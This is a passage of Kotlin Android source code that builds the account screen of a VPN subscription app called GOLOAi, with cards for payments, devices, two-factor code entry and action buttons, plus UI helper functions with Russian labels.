        paymentsContainer = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL }
        paymentsCard.addView(paymentsContainer)
        content.addView(paymentsCard)
        animateIn(paymentsCard)

        settingsCard = cardLayout()
        settingsCard.visibility = View.GONE
        settingsContainer = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL }
        settingsCard.addView(settingsContainer)
        content.addView(settingsCard)
        animateIn(settingsCard)

        devicesCard = cardLayout()
        devicesCard.visibility = View.GONE
        devicesContainer = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL }
        devicesCard.addView(devicesContainer)
        content.addView(devicesCard)
        animateIn(devicesCard)

        codeField = field(
            "Код 2FA из приложения-аутентификатора",
            InputType.TYPE_CLASS_NUMBER or InputType.TYPE_TEXT_VARIATION_VISIBLE_PASSWORD
        )
        backupCodeCheck = CheckBox(this).apply {
            text = "Использовать резервный код"
            textSize = 14f
            setTextColor(pal.textPrimary)
            buttonTintList = ColorStateList.valueOf(pal.accent)
            setPadding(0, dp(4), 0, dp(4))
        }
        verifyButton = primaryButton(VIEW_VERIFY, "Подтвердить код") { }

        twoFactorCard = cardLayout()
        twoFactorCard.addView(textView("Двухфакторная аутентификация", 15f, pal.textPrimary, bold = true))
        twoFactorCard.addView(textView("Введите код из приложения-аутентификатора или резервный код.", 12f, pal.textSecondary))
        twoFactorCard.addView(codeField)
        twoFactorCard.addView(backupCodeCheck)
        twoFactorCard.addView(verifyButton)
        content.addView(twoFactorCard)
        animateIn(twoFactorCard)

        content.addView(sectionTitle("ДЕЙСТВИЯ"))
        val actionsCard = cardLayout()
        actionsCard.addView(
            primaryButton(VIEW_GET_KEY, "Получить VPN-ключ и импортировать") { }
        )
        actionsCard.addView(
            secondaryButton(VIEW_PLANS, "Тарифы и функции") { }
        )
        actionsCard.addView(
            secondaryButton(VIEW_LOGOUT, "Выйти из аккаунта") { }
        )
        content.addView(actionsCard)
        animateIn(actionsCard)

        showTwoFactor(false)
        scroll.addView(content)
        return scroll
    }

    private fun headerCard(): View {
        val header = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            gravity = Gravity.CENTER_VERTICAL
            setPadding(dp(18), dp(18), dp(18), dp(18))
            background = GradientDrawable(
                GradientDrawable.Orientation.TL_BR,
                intArrayOf(pal.headerStart, pal.headerEnd)
            ).apply { cornerRadius = dp(22).toFloat() }
            elevation = dp(4).toFloat()
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT
            ).apply { bottomMargin = dp(14) }
        }
        val icon = ImageView(this).apply {
            setImageResource(R.drawable.ic_account_animated)
            layoutParams = LinearLayout.LayoutParams(dp(56), dp(56)).apply { marginEnd = dp(14) }
        }
        (icon.drawable as? Animatable)?.start()
        header.addView(icon)

        val column = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL }
        column.addView(textView("GOLOAi", 21f, pal.onHeader, bold = true))
        column.addView(textView("Аккаунт и VPN-ключ по подписке", 13f, pal.onHeaderSoft))
        header.addView(column)
        return header
    }

    private fun dp(value: Int): Int = (value * resources.displayMetrics.density).toInt()

    private fun textView(text: String, size: Float, color: Int, bold: Boolean = false) = TextView(this).apply {
        this.text = text
        textSize = size
        setTextColor(color)
        if (bold) setTypeface(typeface, Typeface.BOLD)
        setPadding(0, dp(3), 0, dp(3))
    }

    private fun sectionTitle(text: String) = TextView(this).apply {
        this.text = text
        textSize = 12f
        letterSpacing = 0.08f
        setTextColor(pal.textSecondary)
        setTypeface(typeface, Typeface.BOLD)
        setPadding(0, dp(18), 0, dp(8))
    }

    private fun field(hint: String, type: Int) = EditText(this).apply {
        this.hint = hint
        inputType = type
        isSingleLine = true
        textSize = 15f
        setTextColor(pal.textPrimary)
        setHintTextColor(pal.textSecondary)
        setPadding(dp(14), dp(12), dp(14), dp(12))
        background = GradientDrawable().apply {
            shape = GradientDrawable.RECTANGLE
            cornerRadius = dp(12).toFloat()
            setColor(pal.chipBg)
            setStroke(dp(1), pal.cardStroke)
        }
        layoutParams = LinearLayout.LayoutParams(
            ViewGroup.LayoutParams.MATCH_PARENT,
            ViewGroup.LayoutParams.WRAP_CONTENT
        ).apply { bottomMargin = dp(10) }
    }

    private fun cardLayout() = LinearLayout(this).apply {
        orientation = LinearLayout.VERTICAL
        setPadding(dp(16), dp(14), dp(16), dp(14))
        background = GradientDrawable().apply {
            shape = GradientDrawable.RECTANGLE
            cornerRadius = dp(18).toFloat()
            setColor(pal.card)
            setStroke(dp(1), pal.cardStroke)
        }
        elevation = dp(1).toFloat()
        layoutParams = LinearLayout.LayoutParams(
            ViewGroup.LayoutParams.MATCH_PARENT,
            ViewGroup.LayoutParams.WRAP_CONTENT
        ).apply { bottomMargin = dp(12) }
    }

    private fun pill(bg: Int) = GradientDrawable().apply {
        shape = GradientDrawable.RECTANGLE
        cornerRadius = dp(999).toFloat()
        setColor(bg)
    }

    private fun badge(text: String, bg: Int, fg: Int) = TextView(this).apply {
        this.text = text
        textSize = 12f
        setTextColor(fg)
        setTypeface(typeface, Typeface.BOLD)
        setPadding(dp(10), dp(4), dp(10), dp(4))
        background = pill(bg)
    }

    private fun primaryButton(id: Int, label: String, onClick: () -> Unit) = MaterialButton(this).apply {
        this.id = id
        text = label
        isAllCaps = false
        cornerRadius = dp(14)
        backgroundTintList = ColorStateList.valueOf(pal.accent)
        setTextColor(pal.onAccent)
        insetTop = 0
        insetBottom = 0
        minHeight = dp(48)
        layoutParams = LinearLayout.LayoutParams(
            ViewGroup.LayoutParams.MATCH_PARENT,
            ViewGroup.LayoutParams.WRAP_CONTENT
        ).apply { bottomMargin = dp(8) }
        setOnClickListener { onClick() }
    }

    private fun secondaryButton(id: Int, label: String, onClick: () -> Unit) = MaterialButton(this).apply {
        this.id = id
        text = label
        isAllCaps = false
        cornerRadius = dp(14)
        backgroundTintList = ColorStateList.valueOf(pal.chipBg)
        setTextColor(pal.textPrimary)
        strokeColor = ColorStateList.valueOf(pal.cardStroke)
        strokeWidth = dp(1)
        insetTop = 0
        insetBottom = 0
        minHeight = dp(46)
        layoutParams = LinearLayout.LayoutParams(
            ViewGroup.LayoutParams.MATCH_PARENT,
            ViewGroup.LayoutParams.WRAP_CONTENT
        ).apply { bottomMargin = dp(8) }
        setOnClickListener { onClick() }
    }

    private fun animateIn(view: View) {
        view.alpha = 0f
        view.translationY = dp(16).toFloat()
        view.animate()
            .alpha(1f)
            .translationY(0f)
            .setStartDelay((animateIndex++ * 55L).coerceAtMost(420L))
            .setDuration(300L)
            .start()
    }

    private companion object {
        const val VIEW_LOGIN = 1001
        const val VIEW_GET_KEY = 1002
        const val VIEW_LOGOUT = 1003
        const val VIEW_VERIFY = 1004
        const val VIEW_PLANS = 1005
        const val VIEW_DASHBOARD_REFRESH = 1006
        const val VIEW_VPN_REFRESH = 1007
    }
}
